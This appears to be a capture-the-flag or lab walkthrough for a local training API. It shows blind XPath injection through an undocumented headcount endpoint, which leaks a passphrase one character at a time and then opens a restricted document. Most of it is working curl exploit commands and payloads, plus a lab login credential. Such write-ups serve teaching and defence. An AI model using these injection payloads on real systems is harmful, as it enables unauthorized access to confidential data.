# REST-09 · Undocumented metrics endpoint: reading a document through count()

**Goal:** open the CFO succession briefing pack SP-03 with its per-reset passphrase.
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** `http://127.0.0.1:8780/api/v2` (undocumented routes).

1. Get a token (see REST-01). The published document ends with
   `"x-generated-from": "/api/v2/api-docs (filtered: x-internal operations removed)"`. Fetch the unfiltered one:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```bash
   curl -s http://127.0.0.1:8780/api/v2/api-docs | python3 -m json.tool | grep -A3 internal
   ```

   It lists `GET /internal/headcount?where=` ("raw filter predicate") and `POST /briefings/{id}/open`.
2. Only a number comes back: `count(/directory/employee[{where}])`.

   ```bash
   curl -s -G -H "Authorization: Bearer $TOKEN" --data-urlencode "where=@listed='true'" http://127.0.0.1:8780/api/v2/internal/headcount
   ```

3. Make the number carry data. `position() <= X` counts X employees (there are 142), so:
   * `where=position() <= count(/directory/*[not(self::employee)])` → 2 other top-level elements;
   * `where=position() <= string-length(name(/directory/*[last()]))` → 10 (`succession`), read letter by letter
     with the index trick below;
   * `where=position() <= string-length(/directory/succession/plan[@id='SP-03']/@passphrase)` → 12.
4. Read each character by its index in the alphabet, one request per character:

   ```bash
   for n in 5 6 7 8 9 10 11 12; do curl -s -G -H "Authorization: Bearer $TOKEN" --data-urlencode "where=position() <= string-length(substring-before('ABCDEFGHJKLMNPQRSTUVWXYZ23456789', substring(/directory/succession/plan[@id='SP-03']/@passphrase,$n,1)))" http://127.0.0.1:8780/api/v2/internal/headcount; done
   ```

   Each count is the index of the character in `ABCDEFGHJKLMNPQRSTUVWXYZ23456789` (0 = A). The first four characters
   are `SPX-`.
5. Open the pack:

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"passphrase":"SPX-XXXXXXXX"}' http://127.0.0.1:8780/api/v2/briefings/SP-03/open
   ```

   The lab is solved.
6. The patched build refuses `where` and offers only the bound `department` and `site` filters.
